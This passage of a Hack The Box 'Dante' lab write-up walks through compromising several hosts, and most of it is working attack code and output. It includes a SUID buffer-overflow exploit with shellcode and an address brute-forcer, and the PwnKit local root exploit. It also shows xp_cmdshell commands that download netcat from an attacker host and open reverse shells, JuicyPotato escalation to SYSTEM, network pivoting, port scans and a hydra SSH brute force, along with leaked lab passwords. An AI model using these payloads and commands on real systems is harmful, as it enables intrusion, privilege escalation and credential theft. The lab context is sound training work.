uid=1001(julian) gid=1001(julian) groups=1001(julian)
```

now time for priv esc!
interesting findings on SUID Binary search...

```zsh
julian@DANTE-ADMIN-NIX05:~$ find / -perm -4000 2>/dev/null
...
...
/usr/sbin/readfile
...
...
```

very unusual file

```zsh
julian@DANTE-ADMIN-NIX05:~$ /usr/sbin/readfile /root/flag.txt
Error reading file located at /root/flag.txt
```

lets scp to our machine and analyse the binary in IDA Pro!

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char dest[80]; // [rsp+10h] [rbp-50h] BYREF

  if ( argc <= 1 )
  {
    printf("Syntax: %s </path/to/file>\n", *argv);
    exit(0);
  }
  setresuid(0, 0, 0);
  strcpy(dest, argv[1]);
  printf("Error reading file located at %s\n", dest);
  return 0;
}
```

that's the main function which already speaks a lot
`dest[]` is a char array with size 80 and it copies the user input in `dest[]` using `strcpy()`

classic SUID buffer overflow!

```zsh
julian@DANTE-ADMIN-NIX05:~$ ls -la
total 80
drwxr-xr-x 16 julian julian 4096 Apr 14  2021 .
drwxr-xr-x  3 root   root   4096 Apr 14  2021 ..
lrwxrwxrwx  1 root   root      9 Jul 29  2020 .bash_history -> /dev/null
-rw-r--r--  1 julian julian  220 Jun 29  2020 .bash_logout
-rw-r--r--  1 julian julian 3771 Jun 29  2020 .bashrc
drwxr-xr-x 12 julian julian 4096 Apr 14  2021 .cache
drwxr-xr-x 11 julian julian 4096 Apr 14  2021 .config
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Desktop
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Documents
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Downloads
lrwxrwxrwx  1 root   root      9 Jul 29  2020 .gdb_history -> /dev/null
-rw-rw-r--  1 julian julian   22 Jun 29  2020 .gdbinit
drwx------  3 julian julian 4096 Apr 14  2021 .gnupg
drwxr-xr-x  3 julian julian 4096 Apr 14  2021 .local
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Music
drwxrwxr-x  4 julian julian 4096 Apr 14  2021 peda
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Pictures
-rw-r--r--  1 julian julian  807 Jun 29  2020 .profile
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Public
drwx------  2 julian julian 4096 Apr 14  2021 .ssh
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Templates
drwxr-xr-x  2 julian julian 4096 Apr 14  2021 Videos
```

we also have peda folder
now our goal is to control RIP and execute `/bin/sh -p` 

okay so
```
julian@DANTE-ADMIN-NIX05:~$ file /usr/sbin/readfile
/usr/sbin/readfile: setuid, setgid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=f1f5fb3ca1428c5e44255bee053cc6364705f494, for GNU/Linux 3.2.0, not stripped
```

```
julian@DANTE-ADMIN-NIX05:~$ cat /proc/sys/kernel/randomize_va_space
0
```

```zsh
❯ checksec readfile
[*] '/home/nicetrykiddo/data/HackTheBox/Dante/DANTE-ADMIN-NIX05/readfile'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        PIE enabled
    Stack:      Executable
    RWX:        Has RWX segments
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

No canary, stack executable, NO KASLR
so offset should be
```
dest[80]
saved RBP => 8 (since on 64-bit RBP is 8bytes)
RIP Offset => 88
```

cool so lets get our hands dirty!

```zsh
julian@DANTE-ADMIN-NIX05:~$ gdb -q --args /usr/sbin/readfile $(python3 -c 'print("A"*88+"B"*8)')
Reading symbols from /usr/sbin/readfile...
(No debugging symbols found in /usr/sbin/readfile)
gdb-peda$ run
Starting program: /usr/sbin/readfile AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB
Error reading file located at AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBB

Program received signal SIGSEGV, Segmentation fault.
[----------------------------------registers-----------------------------------]
RAX: 0x0 
RBX: 0x555555555240 (<__libc_csu_init>:	endbr64)
RCX: 0x0 
RDX: 0x0 
RSI: 0x5555555592a0 ("Error reading file located at ", 'A' <repeats 88 times>, "BBBBBBBB\n")
RDI: 0x7ffff7fb24c0 --> 0x0 
RBP: 0x4141414141414141 ('AAAAAAAA')
RSP: 0x7fffffffe3b8 ("BBBBBBBB")
RIP: 0x555555555238 (<main+143>:	ret)
R8 : 0x0 
R9 : 0x7f 
R10: 0x555555556048 --> 0x3b031b010000000a 
R11: 0x246 
R12: 0x5555555550c0 (<_start>:	endbr64)
R13: 0x7fffffffe4a0 --> 0x2 
R14: 0x0 
R15: 0x0
EFLAGS: 0x10206 (carry PARITY adjust zero sign trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
   0x55555555522d <main+132>:	call   0x5555555550a0 <printf@plt>
   0x555555555232 <main+137>:	mov    eax,0x0
   0x555555555237 <main+142>:	leave  
=> 0x555555555238 <main+143>:	ret    
   0x555555555239:	nop    DWORD PTR [rax+0x0]
   0x555555555240 <__libc_csu_init>:	endbr64 
   0x555555555244 <__libc_csu_init+4>:	push   r15
   0x555555555246 <__libc_csu_init+6>:	lea    r15,[rip+0x2b53]        # 0x555555557da0
[------------------------------------stack-------------------------------------]
0000| 0x7fffffffe3b8 ("BBBBBBBB")
0008| 0x7fffffffe3c0 --> 0x100000000 
0016| 0x7fffffffe3c8 --> 0x7fffffffe4a8 --> 0x7fffffffe6f8 ("/usr/sbin/readfile")
0024| 0x7fffffffe3d0 --> 0x2f7fac618 
0032| 0x7fffffffe3d8 --> 0x5555555551a9 (<main>:	endbr64)
0040| 0x7fffffffe3e0 --> 0x555555555240 (<__libc_csu_init>:	endbr64)
0048| 0x7fffffffe3e8 --> 0x9c953d32d5cb2079 
0056| 0x7fffffffe3f0 --> 0x5555555550c0 (<_start>:	endbr64)
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value
Stopped reason: SIGSEGV
0x0000555555555238 in main ()
```

cool we already see `RBP: 0x4141414141414141 ('AAAAAAAA')` and `RSP: 0x7fffffffe3b8 ("BBBBBBBB")`

now at  `=> 0x555555555238 <main+143>:	ret    `  when this return happens CPU will pop the 8 bytes from `RSP` to `RIP` 
so 88 in hex would be `0x58`
`RSP: 0x7fffffffe3b8`
now we can calculate where our buffer starts `0x7fffffffe3b8 - 0x58 = 0x7fffffffe360`
so return to `0x7fffffffe360`  (unless we are using NOP sled)
since our payload would be `shellcode + padding + return address`

lets generate our payload using msfvenom!

```zsh
❯ msfvenom -p linux/x64/exec CMD='/bin/bash' -f python -b '\x00'
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
Found 3 compatible encoders
Attempting to encode payload with 1 iterations of x64/xor
x64/xor succeeded with size 87 (iteration=0)
x64/xor chosen with final size 87
Payload size: 87 bytes
Final size of python file: 447 bytes
buf =  b""
buf += b"\x48\x31\xc9\x48\x81\xe9\xfa\xff\xff\xff\x48\x8d"
buf += b"\x05\xef\xff\xff\xff\x48\xbb\x45\x38\x89\x1c\x36"
buf += b"\x24\x41\xaf\x48\x31\x58\x27\x48\x2d\xf8\xff\xff"
buf += b"\xff\xe2\xf4\x0d\x80\xa6\x7e\x5f\x4a\x6e\xdc\x2d"
buf += b"\x38\x10\x4c\x62\x7b\x13\xc9\x2d\x15\xea\x48\x68"
buf += b"\x76\xa9\xa5\x45\x38\x89\x33\x54\x4d\x2f\x80\x27"
buf += b"\x59\xfa\x74\x36\x72\x16\xfb\x1b\x52\xb2\x44\x39"
buf += b"\x21\x41\xaf"
```

well thats too big it leaves no space for NOP sled
lets check searchsploit shellcodes

```zsh
Linux/x64 - Execute /bin/sh Shellcode (24 bytes)                                                   | linux_x86-64/43550.c
```

24 bytes lets use that

```
char code[] = "\x6a\x3b\x58\x99\x52\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x53\x54\x5f\x52\x57\x54\x5e\x0f\x05";
// char code[] = "\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05";
```

in py

```
from pwn import p64
ret = 0x00007fffffffe360
payload = b"\x90" * 40
payload += b"\x6a\x3b\x58\x99\x52\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x53\x54\x5f\x52\x57\x54\x5e\x0f\x05"
payload += b"A" * (88 - len(payload))
payload += p64(ret)[:6]
```

40 NOPs + ~24 shellcode = ~64 bytes  
88 - 64 = ~24 bytes padding

now our payload looks like this

cool lets write it in py file and execute on the server

```python
import os, struct
ret = 0x00007fffffffe370
sc = b"\x6a\x3b\x58\x99\x52\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x53\x54\x5f\x52\x57\x54\x5e\x0f\x05"
payload  = b"\x90" * 40
payload += sc
payload += b"A" * (88 - len(payload))
payload += struct.pack("<Q", ret)[:6]
print(payload.hex())
os.execve(b"/usr/sbin/readfile", [b"readfile", payload], os.environ)
```

since the gdb's user stack address is not guaranteed so that didnt work out well
but what we can do it is modify it to brute the address in the similar range

```python
import subprocess, struct

sc = b"\x6a\x3b\x58\x99\x52\x48\xbb\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x53\x54\x5f\x52\x57\x54\x5e\x0f\x05"
path = b"/usr/sbin/readfile"

for ret in range(0x7fffffffd000, 0x7ffffffff000, 8):
    rb = struct.pack("<Q", ret)[:6]

    if b"\x00" in rb:
        continue

    payload  = b"\x90" * 40
    payload += sc
    payload += b"A" * (88 - len(payload))
    payload += rb

    if b"\x00" in payload:
        continue

    print(f"trying {hex(ret)}", flush=True)
    subprocess.run([path, payload], env={})
```

taking caring of the address which ends in 00 since they create null bytes

```zsh
trying 0x7fffffffef88
Error reading file located at ����������������������������������������j;X�RH�//bin/shST_RWT^AAAAAAAAAAAAAAAAAAAAAAAA�����
# id
uid=0(root) gid=1001(julian) groups=1001(julian)
# cat /root/flag.txt
DANTE{0verfl0wing_l1k3_craz33!}
# 
```


# What do we have here?! - 172.16.2.101
let's see what other hosts are available from nx05

```sh
bash-5.0# for s in {1..30}; do echo "---172.16.$s.0/24---"; for i in {1..254}; do ping -c1 -W1 172.16.$s.$i >/dev/null 2>&1 && echo 172.16.$s.$i; done; done
---172.16.1.0/24---
---172.16.2.0/24---
172.16.2.5
172.16.2.6
172.16.2.101
```

`172.16.2.101` there we have it
lets pivot
```conf
❯ cat pc-nix05.conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1084
```

our machine : `❯ proxychains -q -f pc-dc02.conf ssh -D 1084 -i nix05_root root@172.16.2.101`

now I tried nmap with my machine but well it was slow so using nix05 to test open ports on `172.16.2.6`

```sh
root@DANTE-ADMIN-NIX05:~# seq 1 10000 | xargs -P200 -I{} bash -c 'timeout 1 bash -c "echo >/dev/tcp/172.16.2.6/{}" 2>/dev/null && echo "{} open"'
22 open

```

port 22
ssh with same user `julian:manchesterunited` works

```sh
julian@DANTE-ADMIN-NIX06:~$ cat flag.txt
DANTE{H1ding_1n_th3_c0rner}
```

# It doesn't get any easier than this - 172.16.2.6

we have a Screenshot here as well as a file named SQL

```bash
julian@DANTE-ADMIN-NIX06:~$ ls -R
.:
Desktop  Documents  Downloads  examples.desktop  flag.txt  Music  Pictures  Public  Templates  Videos

./Desktop:
SQL

./Documents:

./Downloads:

./Music:

./Pictures:
'Screenshot from 2020-08-10 02-47-42.png'

./Public:

./Templates:

./Videos:
```

lets scp and look at it

![[Screenshot from 2020-08-10 02-47-42.png]]

```bash
julian@DANTE-ADMIN-NIX06:~$ cat Desktop/SQL
Hi Julian
I've put this on your personal desktop as its probably the most secure 
place on the network!

Can you please ask Sophie to change her SQL password when she logs in
again? I've reset it to TerrorInflictPurpleDirt996655 as it stands, but
obviously this is a tough one to remember

Maybe we should all get password managers?

Thanks,
James
```

cool
lets keep searching

```
julian@DANTE-ADMIN-NIX06:/home$ ls
julian  plongbottom
```

wow `plongbottom` is also present on the target
since our xlsx file had the user we will now try to bruteforce the password using pass.txt

```zsh
❯ proxychains -q -f ../DANTE-ADMIN-NIX05/pc-nix05_3.conf hydra -l plongbottom -P pass.txt -s 22 -t 4 -f ssh://172.16.2.6
...
...
[DATA] max 4 tasks per 1 server, overall 4 tasks, 19 login tries (l:1/p:19), ~5 tries per task
[DATA] attacking ssh://172.16.2.6:22/
[22][ssh] host: 172.16.2.6   login: plongbottom   password: PowerfixSaturdayClub777
1 of 1 target successfully completed, 1 valid password found
```

we have another user!
`plongbottom:PowerfixSaturdayClub777`

```bash
plongbottom@DANTE-ADMIN-NIX06:~$ sudo -l
[sudo] password for plongbottom: 
Matching Defaults entries for plongbottom on localhost:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User plongbottom may run the following commands on localhost:
    (ALL : ALL) ALL
```

now we get elevated shell

```bash
plongbottom@DANTE-ADMIN-NIX06:~$ sudo su
root@DANTE-ADMIN-NIX06:/home/plongbottom# cat /root/flag.txt
DANTE{Alw4ys_check_th053_group5}
```

another way 

```bash
julian@DANTE-ADMIN-NIX06:/$ find / -perm -4000 2>/dev/null
...
...
/bin/umount
/usr/bin/pkexec
/usr/bin/newgrp
...
...
```

`pkexec` 
`pkexec 0.105`
well we have `CVE-2021-4034` 
since the machine doesnt have gcc make or cc
we have to compile the binary locally and scp it!
`pwnkit.so` as well as `cve-2021-4034`
`https://github.com/berdav/CVE-2021-4034`

```bash
julian@DANTE-ADMIN-NIX06:~$ echo 'module UTF-8// PWNKIT// pwnkit 1' > gconv-modules
julian@DANTE-ADMIN-NIX06:~$ mkdir -p 'GCONV_PATH=.'
julian@DANTE-ADMIN-NIX06:~$ cp /bin/true 'GCONV_PATH=./pwnkit.so:.'
julian@DANTE-ADMIN-NIX06:~$ chmod +x cve-2021-4034 pwnkit.so 'GCONV_PATH=./pwnkit.so:.'
julian@DANTE-ADMIN-NIX06:~$ ./cve-2021-4034
# whoami
root
# cd /root
# cat flag.txt
DANTE{Alw4ys_check_th053_group5}
# 
```

seems like this was not intended path but should work!


# Fail 2: The Sequel - 172.16.1.5

```bash
julian@DANTE-ADMIN-NIX06:~$ cat Desktop/SQL
Hi Julian
I've put this on your personal desktop as its probably the most secure 
place on the network!

Can you please ask Sophie to change her SQL password when she logs in
again? I've reset it to TerrorInflictPurpleDirt996655 as it stands, but
obviously this is a tough one to remember

Maybe we should all get password managers?

Thanks,
James
```
again back on this!
there is a mssql service running on `172.16.1.5` lets check using Impacket!

```zsh
❯ proxychains -q mssqlclient.py sophie@172.16.1.5
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

Password:
[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DANTE-SQL01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(DANTE-SQL01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (sophie  dbo@master)>
```

`TerrorInflictPurpleDirt996655` works and we are in!
lets try to exploit this using `xp_cmdshell`
lets check if we have sysadmin rights

```sql
SQL (sophie  dbo@master)> SELECT IS_SRVROLEMEMBER('sysadmin')
    
-   
1   
```

```sql
xp_cmdshell                                   0            1              1            1   
SQL (sophie  dbo@master)> xp_cmdshell "whoami"
output                        
---------------------------   
nt service\mssql$sqlexpress   
NULL                          
SQL (sophie  dbo@master)> 
```

now since that option is already turned on we can proceed
if it were not turned on we can use the following cmd to turn it on

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

```sql
SQL (sophie  dbo@master)> xp_cmdshell "whoami"
output                        
---------------------------   
nt service\mssql$sqlexpress   
NULL                 
```

```cmd
SQL (sophie  dbo@master)> xp_cmdshell "dir C:\Users\"
output                                                        
-----------------------------------------------------------   
 Volume in drive C has no label.                              
 Volume Serial Number is E202-AF4B                            
NULL                                                          
 Directory of C:\Users                                        
NULL                                                          
31/07/2020  17:19    <DIR>          .                         
31/07/2020  17:19    <DIR>          ..                        
22/03/2021  12:28    <DIR>          Administrator             
08/01/2021  13:52                24 flag.txt                  
22/03/2021  12:28    <DIR>          MSSQL$SQLEXPRESS          
22/03/2021  12:26    <DIR>          Public                    
02/03/2021  12:32    <DIR>          sophie                    
22/03/2021  12:28    <DIR>          SQLTELEMETRY$SQLEXPRESS   
               1 File(s)             24 bytes                 
               7 Dir(s)   6,232,219,648 bytes free            
NULL  
```

```sql
SQL (sophie  dbo@master)> xp_cmdshell "type C:\Users\flag.txt"
output                     
------------------------   
DANTE{Mult1ple_w4Ys_in!}
```

# I prefer mine with the skins on - 172.16.1.5

transfer nc to machine and execute it

```sql
SQL (sophie  dbo@master)> xp_cmdshell "powershell -c iwr http://TUN0:8000/nc64_2.exe -OutFile C:\Windows\Temp\nc.exe"
output   
------   
NULL     
SQL (sophie  dbo@master)> xp_cmdshell "cmd /c C:\Windows\Temp\nc.exe -e cmd.exe TUN0 9001"
```

we have a reverse shell now

```cmd
❯ rlwrap -cAr nc -lvnp 9001
Listening on 0.0.0.0 9001
Connection received on 10.10.110.3 46774
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt service\mssql$sqlexpress

C:\Users>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

there we go! `SeImpersonatePrivilege`
lets use JuicyPotato and Complete DANTE :D!

```cmd
C:\>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is E202-AF4B

 Directory of C:\

31/07/2020  17:40    <DIR>          DB_backups
15/07/2020  11:34    <DIR>          ftp
19/06/2020  13:26    <DIR>          inetpub
16/07/2016  14:23    <DIR>          PerfLogs
06/06/2026  03:06    <DIR>          Program Files
02/07/2020  07:03    <DIR>          Program Files (x86)
16/06/2020  11:23    <DIR>          SQL2019
31/07/2020  17:19    <DIR>          Users
06/06/2026  03:07    <DIR>          Windows
               0 File(s)              0 bytes
               9 Dir(s)   6,231,396,352 bytes free

C:\>cd D*
cd D*

C:\DB_backups>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is E202-AF4B

 Directory of C:\DB_backups

31/07/2020  17:40    <DIR>          .
31/07/2020  17:40    <DIR>          ..
31/07/2020  17:42             1,088 db_backup.ps1
31/07/2020  17:40    <DIR>          SQL
               1 File(s)          1,088 bytes
               3 Dir(s)   6,231,396,352 bytes free
```

interesting file right there!

```
C:\DB_backups>type db*
type db*

db_backup.ps1


# Work in progress database backup script. Adapting from mysql backup script. Does not work yet. Do not use.

$password = 'Alltheleavesarebrown1'
$user = 'sophie'
$cred = New-Object System.Net.NetworkCredential($user, $password, "")

$date = Get-Date
$dateString = $date.Year.ToString() + "-" + $date.Month.ToString() + "-" + $date.Day.ToString()

#Create symbolic link for sqldump.exe in the script folder
$sqldumpLocation = \.sqldump.exe
$backupDest = C:\DB_backups\SQL\sql_backup_"+ $dateString + ".sql"

$execute_sqldump = $sqldumpLocation+" -u"+$cred.UserName+" -p"+$cred.Password +" > " + $backupDest


invoke-expression $execute_sqldump


# use 7zip to compress and encrypt the backup with same password as used to autheticate the sql backup user
# removes the unencrypted .sql file afterwards
# create symbolic link for 7z.exe in the script folder
$sevenzip = ".#7z.exe"
$zipfile = $backupDest.Replace(".sql",".7z")
$execute7zip = $sevenzip+" a -t7z "+$zipfile+" "+$backupDest+" -p"+$cred.Password
invoke-expression $execute7zip
Remove-Item $backupDest

C:\DB_backups>
```

`sophie:Alltheleavesarebrown1`
another credential leak
lets try it on evil-winrm

```zsh
 ❯ proxychains -q evil-winrm -i 172.16.1.5 -u sophie -p 'Alltheleavesarebrown1'
...
...
*Evil-WinRM* PS C:\Users\sophie> upload /home/nicetrykiddo/tools/win/privesc/JuicyPotato.exe
                                        
Info: Uploading /home/nicetrykiddo/tools/win/privesc/JuicyPotato.exe to C:\Users\sophie\JuicyPotato.exe
                                        
Data: 463528 bytes of 463528 bytes copied
                                        
Info: Upload successful!
```

now lets check priv info for sophie

```powershell
*Evil-WinRM* PS C:\Users\sophie> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeAssignPrimaryTokenPrivilege Replace a process level token  Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

interesting! `SeAssignPrimaryTokenPrivilege`

cool so we have `SeImpersonatePrivilege` for sql user and `SeAssignPrimaryTokenPrivilege` for sophie
we can abuse any of these to get SYSTEM

`SeImpersonatePrivilege` :
```cmd
C:\Users>C:\Windows\Temp\JuicyPotato.exe -t * -l 1337 -p "C:\Windows\System32\cmd.exe" -a "/c C:\Windows\Temp\nc.exe -e cmd.exe TUN0 9002"
C:\Windows\Temp\JuicyPotato.exe -t * -l 1337 -p "C:\Windows\System32\cmd.exe" -a "/c C:\Windows\Temp\nc.exe -e cmd.exe TUN0 9002"
Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

```

`SeAssignPrimaryTokenPrivilege`:
```cmd
*Evil-WinRM* PS C:\Users\sophie> .\JuicyPotato.exe -t u -l 1339 -p "C:\Windows\System32\cmd.exe" -a "/c C:\Users\sophie\nc.exe -e cmd.exe TUN0 9003"
Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1339
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessAsUser OK

```


```cmd
C:\Users\Administrator\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is E202-AF4B

 Directory of C:\Users\Administrator\Desktop

14/04/2021  06:39    <DIR>          .
14/04/2021  06:39    <DIR>          ..
08/01/2021  13:51                33 flag.txt
               1 File(s)             33 bytes
               2 Dir(s)   6,230,986,752 bytes free

C:\Users\Administrator\Desktop>type flag.txt
type flag.txt
DANTE{Ju1cy_pot4t03s_in_th3_wild}
```

done!